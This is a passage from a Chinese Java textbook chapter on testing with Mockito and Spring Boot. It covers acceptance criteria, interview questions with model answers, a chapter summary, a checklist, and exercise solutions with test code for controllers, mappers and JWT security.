3. 写 Mapper 测试，确认条件更新在库存不足、已下架、不存在时都返回 0；
4. 写 Controller 切片，先让一个 401 用例通过，证明安全配置已经生效，再补其余用例；
5. 写安全集成测试和 `OrderFlowIT` ，最后用 `TEST_DB_URL` 在 MySQL 上运行一遍。

### 验收标准

- `mvn test` 全部通过，在普通笔记本上 30 秒以内； `mvn verify` 全部通过（没有 Docker 时容器测试允许

被跳过）；

- 规则表中的每一条规则至少有一个测试；每个接口至少有成功、校验或业务失败、401、403 四类用例；
- 故意把 `OrderItem.subtotal()` 的乘法改成加法，至少有一个测试失败；在 `createOrder` 中加一行读取价 格的日志，没有任何测试失败（配套源码中的反面教材 `OverMockedOrderServiceTest` 除外，它正是用来 演示这一点的）；

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### 测试中没有 mock 实体、DTO、 Clock 和被测类本身，没有依赖下标的字段错误断言，没有不带类型的 never() 重载验证。

### 配套源码 ch49-mockito-spring-test 是一份参考实现。笔者执行 mvn clean verify 的结果（真实输出，节 选）：

\[INFO\] Tests run: 10, ... -- in com.example.minimall.controller.OrderControllerTest \[INFO\] Tests run: 3, ... -- in com.example.minimall.mapper.OrderMapperTest

\[INFO\] Tests run: 3, ... -- in com.example.minimall.mapper.ProductMapperTest \[INFO\] Tests run: 5, ... -- in com.example.minimall.security.JwtSecurityIntegrationTest \[INFO\] Tests run: 7, ... -- in com.example.minimall.security.OrderAccessMatrixTest

\[INFO\] Tests run: 3, ... -- in com.example.minimall.service.OrderServiceTest$CancelOrder \[INFO\] Tests run: 2, ... -- in com.example.minimall.service.OrderServiceTest$GetOrder \[INFO\] Tests run: 5, ... -- in com.example.minimall.service.OrderServiceTest$CreateOrder \[INFO\] Tests run: 46, Failures: 0, Errors: 0, Skipped: 0

\[WARNING\] Tests run: 1, Failures: 0, Errors: 0, Skipped: 1, ... -- in ...ProductSearchContainerIT \[INFO\] Tests run: 1, Failures: 0, Errors: 0, Skipped: 0, ... -- in com.example.minimall.OrderFlowIT \[INFO\] Tests run: 2, Failures: 0, Errors: 0, Skipped: 1

\[INFO\] BUILD SUCCESS

### （46 个中还包括 MockitoBasicsTest 、 OrderNoGeneratorTest 、 OrderEventListenerTest 与反面教材

### OverMockedOrderServiceTest ，上面省略了它们的行。）

## 扩展挑战

1. 用第 48 章的 JaCoCo 生成覆盖率报告，找出 OrderService 中没有被覆盖的分支，判断它们是否值得补 测试。
2. 在一台有 Docker 的机器（或第 53 章的 GitHub Actions）上运行 ProductSearchContainerIT ，并把

### OrderMapperTest 也改成在容器中运行。

3. 参考第 39 章的并发测试，为下单编写“50 人抢 8 件库存不超卖”的集成测试，思考它为什么不能用 H2

### 代替 MySQL 来证明。

4. 为取消订单增加“只能取消 30 分钟内的订单”规则：先写失败的测试，再修改代码（第 48 章的

### TDD），时间用 Clock.offset 推进。

### 49.18 面试题

## 初级 Beginner

### Q1. Mock 和 Stub 有什么区别？

### 参考答案： 两者都是测试替身。Stub 为被测代码提供预设的返回值，测试断言的是被测代码的结果或状态； Mock 记录自己收到的调用，测试断言的是被测代码有没有以正确的方式调用依赖。例如测试下单时， productMapper.findById(5L) 返回一个商品是 Stub 的用法，验证

### notificationSender.sendOrderCreated(event) 恰好被调用一次是 Mock 的用法。Mockito 创建的对象两种

### 角色都能扮演，同一个替身最好只扮演一种。此外还有 Dummy（占位）、Fake（简化的可用实现，如 Clock.fixed 、H2）和 Spy（包装真实对象）。

### 考察点： 是否理解“状态验证”与“交互验证”的区别，能否用项目中的例子说明，而不是背定义。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**Q2. @Mock 和 @InjectMocks 有什么区别？@InjectMocks 是怎样注入的？** **参考答案：** `@Mock` 为一个依赖创建替身； `@InjectMocks` 创建被测对象，并把 `@Mock` 、 `@Spy` 字段注入进去。 注入策略依次是：参数最多的构造器 → setter → 字段。两者都需要 `@ExtendWith(MockitoExtension.class)` （或 `MockitoAnnotations.openMocks` ）来处理，否则字段为 `null` 。要注意 `@InjectMocks` 的静默失败：构造 器中没有对应替身的参数会传入 `null` ，不会报错。依赖中有 `Clock` 这类不该 mock 的对象时，我更倾向在 `@BeforeEach` 中手工 `new` 被测对象。

**考察点：** 是否知道注入规则和失败时的表现，是否有“构造器注入让测试更简单”的意识。

**Q3. @SpringBootTest 和 @WebMvcTest 有什么区别？** **参考答案：** `@SpringBootTest` 加载整个应用上下文，适合端到端流程、装配和配置的验证，可以配合 MockMvc（模拟的 Servlet 环境）或 `RANDOM_PORT` （真实服务器）。 `@WebMvcTest` 是切片测试，只加载 Controller、 `@ControllerAdvice` 、Filter、Jackson、校验和安全过滤器链等 Web 层组件，不加载 Service、Mapper 和数据源，依赖要用 `@MockitoBean` 提供；它更快，而且失败时问题一定在 Web 层。要 注意它不扫描普通的 `@Configuration` 类，自定义的安全配置需要 `@Import` 。

**考察点：** 是否理解切片的加载范围与适用场景，是否踩过“安全配置没生效”的坑。

**Q4. ArgumentCaptor 是做什么的？什么时候用它？** **参考答案：** 它在验证时捕获传给依赖的实际参数，供后续逐字段断言。适合参数是在被测方法内部创建、测 试拿不到引用、又需要检查多个字段的情况，例如捕获 `orderMapper.insert(order)` 中的订单，断言总金 额、状态和创建时间。只检查一个简单条件时用 `argThat` 更简洁。注意两点：捕获器只用于验证，不用于打 桩；它保存的是引用，被测代码之后修改对象，会捕获到修改后的状态。

**考察点：** 是否会在真实场景中使用捕获器，是否知道“引用而非快照”这个细节。

### 中级 Intermediate

**Q5. 什么时候不应该 mock？过度 mock 有什么问题？** **参考答案：** 不应该 mock 值对象、DTO、record 和实体（直接创建或用构建器）；不 mock 被测类本身； 不 mock 简单的纯函数；有现成 Fake 的类型如 `Clock` 用 Fake；你不拥有且行为复杂的类型（如 `RestClient` 、 `JdbcTemplate` ）应该自己封装接口再 mock 接口。过度 mock 的测试与实现细节耦合：它验证 “调用了什么、按什么顺序、调了几次”，却不检查结果。我做过一个实验：把金额计算的乘法改成加法，过 度 mock 的测试仍然通过；只加一行读取价格的日志，它却失败了。也就是该失败时不失败、不该失败时失 败，最后团队会失去对测试的信任。

**考察点：** 是否有判断力，能否用具体的正反例说明，而不是“mock 越多越好”或“mock 都不好”。

**Q6. @MockitoBean 和 @Mock 有什么区别？为什么不再用 @MockBean？** **参考答案：** `@Mock` 由 Mockito 处理，只是测试类的字段，用于纯单元测试； `@MockitoBean` 由 Spring 测试 框架处理，替身以 Bean 的身份注册进测试上下文，注入给依赖它的 Bean，默认每个测试之后重置，用于 `@WebMvcTest` 、 `@SpringBootTest` 。在切片测试中误用 `@Mock` ，容器里没有这个 Bean，上下文启动失败。 `@MockBean` 是 Spring Boot 的旧注解，3.4 起弃用（3.5 编译时有 removal 警告），Spring Boot 4 中已删

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

除，替代者是 Spring Framework 6.2 的 `@MockitoBean` ，迁移只需改注解和 import。另外 `@MockitoBean` 是上下文缓存钥匙的一部分，组合太多会拖慢测试套件。

**考察点：** 是否了解版本演进，是否理解替身“在不在容器里”的本质区别。

**Q7. 什么是严格桩？遇到 UnnecessaryStubbingException 应该怎么办？** **参考答案：** `MockitoExtension` 默认使用严格桩模式：测试结束时如果有打了桩却从未被调用的方法，报 `UnnecessaryStubbingException` ；被测代码以不同参数调用打过桩的方法，报 `PotentialStubbingProblem` 。 正确的处理是先弄清原因：桩是不是从别的用例复制来的？被测代码是不是走了另一个分支或用了另一个参 数？通常删掉多余的桩、修正参数即可。确实只有部分测试用到的共享桩，用 `lenient()` 放宽这一个，而不 是把整个类改成 LENIENT。严格桩能帮你发现测试与代码之间的误解，我曾用它发现被测代码会先合并同一 商品的数量。

**考察点：** 是否把这个异常当作有用的反馈，而不是要绕过的障碍。

**Q8. 代码依赖当前时间或随机数，怎样写出稳定的测试？** **参考答案：** 把它们变成显式依赖。时间：业务代码从构造器注入 `java.time.Clock` ，用 `LocalDateTime.now(clock)` ，测试传入 `Clock.fixed(...)` ；需要“过一段时间”就用 `Clock.offset` 。例如 测试过期令牌时，用一个一小时前的时钟签发令牌，不需要 `sleep` 。随机数：封装进一个生成器（如 `OrderNoGenerator` ），依赖它的代码在测试中 mock 它返回固定值，生成器自己的测试则只断言格式。不要 mock `Clock` 本身， `Clock.fixed` 是现成的 Fake。

**考察点：** 是否有可测试性设计的意识，是否知道 `Clock` 的标准用法。

### 实践 Practical

**Q9. 你怎样测试一个 Controller？** **参考答案：** 用 `@WebMvcTest(XxxController.class)` 做切片测试， `@Import` 项目自己的安全配置及其依赖的入 口点和处理器，Service 和 `JwtService` 用 `@MockitoBean` 替换；用 MockMvc 构造请求，断言状态码、 `Location` 等响应头、JSON 字段（ `jsonPath` ）；覆盖成功、校验失败（字段错误用过滤表达式匹配，不依赖 顺序）、JSON 格式错误、业务异常映射（404、409 的错误码）、401、403；需要当前用户的用例用自定 义的 `@WithMiniMallUser` 或 `user(...)` 后处理器；校验失败时验证 Service 没有被调用；必要时用捕获器检 查传给 Service 的参数。Controller 测试只测协议转换，不测业务规则，业务规则在 Service 单元测试中覆 盖。

**考察点：** 是否有完整的用例清单，是否清楚 Controller 测试的职责边界。

**Q10. 需要数据库的代码怎么测？H2 够用吗？** **参考答案：** Mapper 用 `@MybatisTest` 切片，默认每个测试回滚；端到端流程用 `@SpringBootTest` 。数据库 的选择：H2（MySQL 模式）启动快、无需安装，适合大多数 SQL 映射测试；但它不是 MySQL，我实测过 三处差异： `LIKE` 和 = 在 MySQL 默认排序规则下不区分大小写而 H2 区分，MySQL 的 `DATETIME` 会把小数 秒四舍五入而 H2 原样保存。所以涉及排序规则、时间精度、方言函数、锁的测试必须在真实 MySQL 上运 行，最好用 Testcontainers 加 `@ServiceConnection` 启动一个与生产版本一致的容器，CI 中提供 Docker。 数据隔离用测试事务回滚、 `@Sql` 重置，或每个测试使用独立数据。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**考察点：** 是否了解 H2 的局限，是否知道 Testcontainers 的用法和数据隔离手段。

**Q11. 你会怎样测试 Spring Security 和 JWT？** **参考答案：** 分两层。切片层： `@WebMvcTest` 导入自己的 `SecurityConfig` ， `JwtService` 用替身；匿名请求断 言 401 和错误码， `@WithMockUser(roles = ...)` 测授权规则，需要用户 id 时用自定义的 `@WithSecurityContext` 注解；还可以给替身 `JwtService` 打桩，让带 Bearer 头的请求经过真实过滤器，验证 有效与过期两条分支。集成层： `@SpringBootTest` 加真实签发的令牌，覆盖有效、过期（用过去的时钟签 发）、伪造签名、角色不足、访问他人资源（应得到 404）；用参数化测试写成权限矩阵。每组安全测试都必 须有“应该被拒绝”的用例。如果项目用的是 OAuth2 资源服务器，还可以用

`SecurityMockMvcRequestPostProcessors.jwt()` 。 **考察点：** 是否知道切片中安全配置不会自动加载，是否覆盖了失败场景。

### 场景 Scenario

**Q12. 测试套件从 2 分钟慢慢涨到了 15 分钟，你会怎样优化？** **参考答案：** 先测量：打开 `org.springframework.test.context.cache` 的 DEBUG 日志，看 `missCount` ，也就 是启动了多少个上下文；再看 surefire 报告中最慢的测试类。常见原因和对策：每个测试类的 `@MockitoBean` 组合、属性、profile 各不相同，导致上下文缓存失效，用统一的基类或组合注解收敛配置；滥用 `@DirtiesContext` ，改用 `@Sql` 或事务回滚隔离数据；本该是单元测试或切片的测试写成了 `@SpringBootTest` ，按测试金字塔下沉；每个测试方法都启动容器，改为 `static` 容器或共享的容器 Bean； 最后才考虑并行执行。同时把 `*IT` 交给 failsafe，提交时只跑快速测试。

**考察点：** 是否知道上下文缓存机制，能否有条理地“先测量、再优化”。

**Q13. 一个金额计算的 bug 上线了，可是那个 Service 的测试覆盖率有 95%，为什么？** **参考答案：** 覆盖率只说明代码“被执行过”，不说明结果“被检查过”。最可能的原因是测试过度 mock： 它 mock 了实体和请求，只验证了 Mapper 被调用、调用顺序和次数，从不断言返回的金额和保存的订单金 额，所以计算写错了测试依然通过。改进方法：用真实的 DTO 和构建器创建数据，期望值手算后写进测试， 先断言结果和保存的数据，再验证必要的交互；用“故意改坏代码，看测试会不会失败”的方式检验测试的有 效性（这就是变异测试的思想）。

**考察点：** 是否理解覆盖率的局限，能否把“测试的有效性”讲清楚。

**Q14. 一个测试在你本地总是通过，在 CI 上偶尔失败，你会怎样排查？** **参考答案：** 先看失败信息和 CI 环境与本地的差异，常见原因有：断言依赖了不确定的顺序（例如 `$.errors[0]` ，Bean Validation 的字段错误顺序没有保证）；依赖了当前时间、时区或随机数；测试之间共 享数据，执行顺序变化后互相影响（例如在 `RANDOM_PORT` 测试上以为 `@Transactional` 会回滚）；依赖了本 机的环境变量或数据库状态；H2 与 MySQL 的行为差异；并发与超时。排查时先在本地用与 CI 相同的命令 和随机顺序重复运行，把不确定的因素变成确定的（注入 `Clock` 、过滤表达式代替下标、 `@Sql` 重置数据）， 修好之前把它隔离并登记，绝不允许“重跑一下就好”成为习惯。

**考察点：** 是否熟悉不稳定测试的典型成因，是否有系统化的排查思路。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### 49.19 本章小结

- **为什么 mock**：单元测试要验证被测类自己的逻辑，就要隔离数据库、外部系统、时间和随机数。依赖从 构造器注入，测试才能替换它们；替身证明的是“在假设成立时逻辑正确”，假设本身由 Mapper 测试和 集成测试验证。
- **测试替身**：Dummy 占位、Stub 提供答案、Fake 是简化的可用实现（ `Clock.fixed` 、H2）、Mock 被事 后验证、Spy 包装真实对象。角色由用法决定。
- **Mockito 基础**： `mock` 创建替身，未打桩的方法返回空值（0、 `null` 、空集合、 `Optional.empty()` ）； `when/given` 打桩， `thenReturn` 可连续返回； `verify/then().should()` 配合 `times` 、 `never` 、 `atLeastOnce` 验证；匹配器与具体值不能混用，具体值用 `eq` 包装； `never()` 遇到重载方法要带类型。
- **注解**： `@ExtendWith(MockitoExtension.class)` 处理 `@Mock` 、 `@Spy` 、 `@Captor` 、 `@InjectMocks` ； `@InjectMocks` 找不到替身时静默传入 `null` ，有不该 mock 的依赖时手工 `new` ；Spy 用 `doReturn` 打 桩。
- **ArgumentCaptor**：捕获在方法内部创建的参数并逐字段断言；只用于验证；保存的是引用。
- **void 方法与严格桩**： `doThrow/doNothing/doAnswer` ； `doAnswer` 可以模拟主键回填；BDDMockito 让测 试与 Given-When-Then 一致；严格桩报告多余的桩和参数不匹配，是免费的审查员。
- **该 mock 什么**：外部系统、慢依赖、非确定性依赖、跨边界协作者。**不该 mock 什么**：值对象与 DTO、 被测类本身、纯函数、有现成 Fake 的类型、你不拥有的复杂类型（先封装接口）。过度 mock 的测试该 失败时不失败、不该失败时失败。
- **测试切片**： `@WebMvcTest` 只加载 Web 层， `@MybatisTest` 只加载数据层， `@SpringBootTest` 加载全部； 切片通过限定自动配置和组件扫描实现，不扫描普通 `@Configuration` 。上下文按配置缓存， `@MockitoBean` 组合是缓存钥匙的一部分。
- **MockMvc 与 @MockitoBean**： `perform → andExpect → andDo` ； `@MockitoBean` 把替身注册进容器，替 代已弃用的 `@MockBean` 。断言状态码、响应头、错误码与字段错误，字段错误用过滤表达式，不依赖顺 序。
- **安全测试**：切片中 `@Import` 自己的安全配置，否则测的是 Boot 的默认规则； `@WithMockUser` 只测授权， 需要用户 id 用自定义注解或 `user(...)` ；真实签发的 JWT 覆盖有效、过期、伪造、越权。
- **数据库**：H2 快但不是 MySQL（大小写比较、DATETIME 小数秒实测不同）；Testcontainers + `@ServiceConnection` 提供真实 MySQL，需要 Docker；没有 Docker 时用 `disabledWithoutDocker` 跳 过，CI 中必须运行。
- **测试数据**： `@Sql` 重置数据；测试事务只在同一线程内有效， `RANDOM_PORT` 测试不会回滚；测试数据构建 器让每个测试只写关键字段。
- **测试金字塔**：大量毫秒级单元测试，适量切片与集成测试，少量端到端测试； `*Test` 由 surefire 在 `mvn` `test` 运行， `*IT` 由 failsafe 在 `mvn verify` 运行。

**知识连接** **后续章节**

- 第 51 章安装 Docker 后，运行本章的 `ProductSearchContainerIT` 和 `TestMiniMallApplication` ；
- 第 53 章在 GitHub Actions 中把单元、切片测试与需要数据库的集成测试分开运行（用 JUnit 5 标 签区分），并介绍在自带 Docker 的运行器上执行 Testcontainers；

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

- 第 55 章重构时，本章的 Service 与 Controller 测试就是安全网；第 57 章用同样的方式测试 `RestClient` 调用与幂等逻辑；
- 第 62–65 章为 LearnHub 编写完整的分层测试套件。

### 49.20 掌握检查清单（Mastery Checklist）

我能说出一个依赖应该被替换的四类理由，并能区分 Dummy、Stub、Fake、Mock、Spy。 我能不看资料写出 Mockito 的打桩、连续打桩、异常打桩、验证次数和参数匹配器，并解释匹配器混用

为什么会报错。 我能为一个有 5 个以上依赖的 Service 编写单元测试：用捕获器检查保存的数据，用 `doAnswer` 模拟主键

回填，并说明这些测试证明不了什么。 我能看出一个测试是否过度 mock，并把它改写成“先断言结果、再验证必要交互”的测试。 我能根据被测内容在单元测试、 `@WebMvcTest` 、 `@MybatisTest` 、 `@SpringBootTest` 、 `RANDOM_PORT` 之间做

出选择，并说出各自加载哪些 Bean。 我能用 MockMvc 为一个接口写出成功、校验失败、格式错误、业务错误、401、403 六类用例，并断言

统一错误体。 我能在切片测试中正确加载自定义安全配置，并解释“全部 401/403”“找不到 Filter 依赖的 Bean”这

两类问题的根因。 我能用真实签发的 JWT 编写安全集成测试，覆盖过期、伪造和越权访问。

我能说出 H2 与 MySQL 的至少两处行为差异，并用 Testcontainers 和 `@ServiceConnection` 编写容器测 试。

我能判断测试事务何时有效、何时无效，并在 `RANDOM_PORT` 测试中用 `@Sql` 隔离数据。 我能读懂 `UnnecessaryStubbingException` 、 `PotentialStubbingProblem` 、

`InvalidUseOfMatchersException` 与 `Could not find a valid Docker environment` ，并给出修复。 我能为一个项目设计测试分层与 CI 运行策略，并用上下文缓存日志找出测试套件变慢的原因。

### 49.21 练习答案与解析

**练习 49-1 解答**　（1）Dummy：只为填满构造器参数，测试 `getOrder` 时从未被调用。（2）Stub：为被 测代码提供预设的答案，测试不检查它被怎样调用。（3）Fake：一个真正能工作的 `Clock` 实现，只是时间 不走。（4）Mock：测试事后验证它收到了正确的调用。（5）Spy：包装真实的 `ArrayList` ，大部分行为是 真实的，只替换了 `size()` 。（6）Fake：H2 是 MySQL 的一个简化替代品，能执行 SQL，但行为与 MySQL 有差异（49.13.1 节）。判断的关键是看替身在测试中**提供数据**还是**被检查**。

**练习 49-2 解答**　`Clock` 有现成的 Fake： `Clock.fixed` 行为完整、简单可靠。mock 它反而要知道 `LocalDateTime.now(clock)` 内部调用了 `instant()` 和 `getZone()` ，49.7.4 节的反例就为此写了两个桩，这 是典型的与实现细节耦合。 `OrderNoGenerator` 是我们自己写的、只有一个方法的类，结果含有随机数，在 `OrderServiceTest` 中它是**协作者**，替换成返回固定订单号的替身，才能精确断言保存的订单号。而在 `OrderNoGeneratorTest` 中，它是**被测对象**，不能 mock 被测对象本身；它的时间依赖用 `Clock.fixed` 固 定，随机部分无法预测，就只断言格式（ `matches("20260315083000700\\d{6}")` ）和长度。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**练习 49-3 解答**

| **注解** | **由谁处理** | **在 Spring 容器中吗** | **适合场景** |
| --- | --- | --- | --- |
| `@Mock` | `MockitoExtension` | 否 | 纯单元测试中的依赖 |
| `@Spy` | `MockitoExtension` | 否 | 单元测试中只想替换真实对象的个别方法 |
| `@MockitoBean` | Spring 测试框架 | 是，替换或补上同类型 Bean | 切片或集成测试中替换 Service、外部系统 |
| `@MockitoSpyBean` | Spring 测试框架 | 是，包装容器中的真实 Bean | 集成测试中保留真实行为、只验证调用 |

### 在 `@WebMvcTest` 中用 `@Mock` 代替 `@MockitoBean` ，替身不在容器里，Controller 无法注入，上下文启动失败

### （练习 49-13）。

**练习 49-4 解答**　（1）Service 单元测试：纯计算规则，替换 Mapper 后毫秒级验证（49.8 节）。（2） Mapper 切片测试：必须真正执行 SQL， `@MybatisTest` 默认回滚（ `ProductMapperTest` ）。（3）Controller 切片测试：JSON 由 Spring MVC 的消息转换器生成， `@WebMvcTest` 中用 `jsonPath` 断言字段名和 `createdAt` 的格式。（4）切片测试即可：导入自己的 `SecurityConfig` ， `@WithMockUser(roles =` `"MERCHANT")` ，断言 403 和 `FORBIDDEN` ；再在真实 JWT 的集成测试中覆盖一次。（5）容器测试或真实 MySQL：H2 上 `LIKE` 区分大小写，结果相反（49.13.1 节）。（6）不带 `@Transactional` 的集成测试：需 要真实的事务提交与回滚，第 39 章的 `OrderNotificationTest` 就是这样写的；单元测试中事件发布器是替 身，不存在“提交后”这件事。

### 练习 49-5 解答　打印结果依次为 `1` 、 `0` 、 `0` 、 `0` 、 `false` 。前三行： `thenReturn(1, 0)` 是连续打桩，第一

### 次返回 1，之后一直返回最后一个值 0。第四行：参数 `(5L, 2)` 没有匹配的桩，返回 `int` 的默认值 0。第五 行：返回 `Optional` 的方法未打桩时返回 `Optional.empty()` 。

### 第一个 `verify` 通过： `decreaseStock(5L, 1)` 恰好被调用了 3 次。第二个 `verify` 失败，因为 `anyLong()` 、 `anyInt()` 匹配了全部 4 次调用，而 `verify(m)` 要求恰好一次（真实输出，节选）：

```
org.mockito.exceptions.verification.TooManyActualInvocations:productMapper.decreaseStock(
    <any long>,
    <any integer>
);
Wanted 1 time:
-> at ...Exercise5Test.predict(Exercise5Test.java:27)But was 4 times:
```

**练习 49-6 解答**　上下文在启动阶段失败，所有测试同时报错，笔者实测的描述为： `Parameter 1 of method` `securityFilterChain in com.example.minimall.config.SecurityConfig required a bean of type` `'com.example.minimall.security.JwtService' that could not be found.` 。“method securityFilterChain”说明缺少的 Bean 是 `@Bean` 方法的参数，而不是某个构造器的参数；参数从 0 开始编 号，参数 0 是 `HttpSecurity` ，参数 1 正是 `JwtService` 。 `JwtService` 是 `@Service` ，不在 `@WebMvcTest` 的 扫描范围内，补上 `@MockitoBean JwtService jwtService;` 即可。

### 练习 49-7 解答　四处问题：

1. **用** `@SpringBootTest` **测一条金额规则**：启动整个应用要几秒钟，换成 49.8 节那样的 Mockito 单元测试只 要几毫秒。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

2. **只替换 ProductMapper** **、其余都是真实的**：订单会真的写进数据库，库存却没有扣减，测试运行在一个 “一半真一半假”的系统上；它的 @MockitoBean 组合还让这个测试类独占一个上下文。要么全部替换 （单元测试），要么全部真实（集成测试）。
3. **isEqualTo(new BigDecimal("12999.0"))** ： BigDecimal.equals 比较精度，计算结果是 12999.00 ，即使 金额正确也会失败。用 isEqualByComparingTo("12999.00") 。
4. **verify(eventPublisher, never()).publishEvent(any())** ： any() 选中了 publishEvent(ApplicationEvent) 重载，而 record 事件走的是 publishEvent(Object) ，这个断言永远通 过（49.3.3 节）；何况下单成功本来就应该发布事件，断言的意图本身就错了。还要注意，在 Spring 测 试里这个替身根本到不了 OrderService ： ApplicationEventPublisher 由应用上下文自己充当，笔者实 测加了 @MockitoBean ApplicationEventPublisher 之后， OrderService 注入的仍然是应用上下文，替身 从未被调用。想验证事件，就像 49.8 节那样在纯单元测试中手工传入替身，或者像 OrderFlowIT 那样验 证监听器调用的外部系统替身。

$.errors\[0\].field 的隐患是顺序：字段错误收集自一个 Set ，笔者实测同一请求连续三次得到的顺序不 同，这个断言会时好时坏。改为 $.errors\[?(@.field == 'items\[0\].productId')\].message 。 **练习 49-8 解答**　共 4 个上下文。A 一个；B 多了一个 @MockitoBean ，替身集合不同，是另一把缓存钥匙， 单独一个；C 与 D 共用一个， @Transactional 由测试执行监听器处理，不属于上下文配置——配套工程中带 @Transactional 的 OrderAccessMatrixTest 正是复用了 JwtSecurityIntegrationTest 的上下文，7 个测试 只用了 0.3 秒左右；E 多了 @MockitoBean ，又是一个。

### 练习 49-9 解答　参考配套源码 OrderServiceTest$GetOrder 中的测试（节选）：

**Java**

@Test void ownOrder\_returnsOrderWithItems() {

 given(orderMapper.findByIdAndUserId(1001L, 7L)) .willReturn(Optional.of(anOrder().build()));

 given(orderItemMapper.findByOrderId(1001L)).willReturn(List.of( OrderItem.snapshotOf(aProduct().build(), 1),

 OrderItem.snapshotOf( aProduct().id(16).name("无线鼠标 M2").price("129.00").build(), 2)));

 OrderResponse response = orderService.getOrder(7L, 1001L);

 assertThat(response.id()).isEqualTo(1001L); assertThat(response.items()).extracting(OrderItemResponse::subtotal)

 .usingElementComparator(BigDecimal::compareTo) .containsExactly(new BigDecimal("12999"), new BigDecimal("258"));

 assertThat(response.remark()).isNull(); _// remark 不入库，查询时为 null_ then(productMapper).shouldHaveNoInteractions();

}

### 要点： OrderNoGenerator 和事件发布器在这里是 Dummy；

### usingElementComparator(BigDecimal::compareTo) 让集合元素按数值比较，忽略精度； shouldHaveNoInteractions() 确认查询不会去碰库存。49.7.4 节的实验一中，这个测试也因为小计错误而失 败了。

### 练习 49-10 解答　在原始处理器下，测试失败： Status expected:\<400\> but was:\<500\> 。日志显示 MethodArgumentTypeMismatchException: Method parameter 'id': Failed to convert value of type 'java.lang.String' to required type 'java.lang.Long'; For input string: "abc" 被兜底的

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### @ExceptionHandler(Exception.class) 当成了服务器错误。这是客户端的错误，应该返回 400。修复是增加 一个更具体的处理方法（第 35 章的完整处理器中也有它）：

**Java**

@ExceptionHandler(MethodArgumentTypeMismatchException.class) public ResponseEntity\<ErrorResponse\> handleTypeMismatch(MethodArgumentTypeMismatchException e, HttpServletRequest request) {

 ErrorCode code = ErrorCode.MALFORMED\_REQUEST; return build(code, "参数 " + e.getName() + " 的格式不正确", request, List.of());

}

### 修复后测试通过，断言的消息为“参数 id 的格式不正确”，并且 orderService 没有被调用。这个练习说明 了切片测试的另一个价值：逐项检查错误映射时，能发现处理器的遗漏。

### 练习 49-11 解答　参考配套源码 security/OrderAccessMatrixTest （节选）：

**Java**

@ParameterizedTest(name = "{0} {1} {2} -\> {4}") @CsvSource(delimiter = '\|', textBlock = """

 # 用户id \| 方法 \| 路径 \| 角色 \| 期望 0 \| GET \| /api/orders/19 \| - \| 401

 2 \| GET \| /api/orders/19 \| USER \| 200 7 \| GET \| /api/orders/19 \| USER \| 404

 8 \| GET \| /api/orders/19 \| MERCHANT \| 403 4 \| GET \| /api/orders/5 \| USER,MERCHANT \| 200

 2 \| POST \| /api/orders/19/cancel \| USER \| 200 1 \| POST \| /api/orders/16/cancel \| USER,ADMIN \| 409

 """) void matrix(long userId, String method, String path, String roles, int expected)

 throws Exception { MockHttpServletRequestBuilder req = request(HttpMethod.valueOf(method), path);

 if (userId != 0) { _// 0 表示匿名，不带令牌_ String token = jwtService.createAccessToken(userId, "u" + userId,

 Arrays.asList(roles.split(","))); req.header("Authorization", "Bearer " + token);

 } int actual = mockMvc.perform(req).andReturn().getResponse().getStatus();

 assertThat(actual).as("%s %s as user %d", method, path, userId).isEqualTo(expected); }

类上是 @SpringBootTest 、 @AutoConfigureMockMvc 、 @ActiveProfiles("test") 和 @Transactional 。这里 的 @Transactional 是有效的：MockMvc 在测试线程中处理请求，bob 取消 19 号订单的写入会在测试结束 后回滚。数据都来自种子：19 号是 bob 的待支付订单，16 号是 alice 的已支付订单，5 号是 david 的已完 成订单。一张表就是一份可读的权限规格，新增规则时只加一行。

### 练习 49-12 解答　改动及理由：（1）删除 mock(CreateOrderRequest.class) 等，改用 orderOf(16, 2, 5,

1. 和 aProduct() 构建器——它们是值，没有行为可替换；（2）删除 @Mock Clock ，改用 Clock.fixed ，

并因此改为在 @BeforeEach 中手工 new ；（3）增加对返回值的断言（总金额、明细）；（4）用捕获器检查 保存的订单与明细，取代 insert(any()) ；（5）删除 verify(product).getPrice() 、 verifyNoMoreInteractions 和覆盖全部调用的 InOrder ，只在“按 id 升序加锁”的用例中保留顺序验证； （6）用 willAnswer 模拟主键回填，让明细关联的订单 id 可以被断言。改写后的结果就是 49.8 节的 OrderServiceTest 。重做两个实验：实验一（乘法改加法）由“全部通过”变为“两个测试失败，并给出期 望金额与实际金额”；实验二（加日志）由“失败”变为“全部通过”。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**练习 49-13 解答**　`@Mock` 创建的替身只是测试类的一个字段，不是 Spring 容器中的 Bean； `@WebMvcTest` 不加载 `OrderService` ， `OrderController` 的构造器参数 0 无从注入，上下文启动失败。至于这个 `@Mock` 字 段为什么不是 `null` ：Spring Boot 3.5 中已弃用的 `MockitoTestExecutionListener` 仍会初始化 Spring 测试 类里的 Mockito 注解，但它只管字段，不管容器。修复：改为 `@MockitoBean OrderService` `orderService;` 。规则很简单：**纯单元测试用** `@Mock` **，Spring 测试用** `@MockitoBean` 。

**练习 49-14 解答**　`@MybatisTest` 组合了 `@AutoConfigureTestDatabase` ，Spring Boot 3.5 中它的默认值会 把**任何**数据源替换成一个自动生成的嵌入式数据库。于是测试配置中带 `MODE=MySQL` 的 H2 地址被丢弃了，换 上的是默认模式的 H2；种子脚本第一句 `SET NAMES utf8mb4` 是 MySQL 语法，默认模式的 H2 不认识。排查 时可以把测试日志级别调到 INFO，能看到第 33 章展示过的 `Replacing 'dataSource' DataSource bean with` `embedded version` 。修复：

**Java**

```
@MybatisTest
@AutoConfigureTestDatabase(replace = AutoConfigureTestDatabase.Replace.NONE)
@ActiveProfiles("test")
class ProductMapperTest { ... }
```

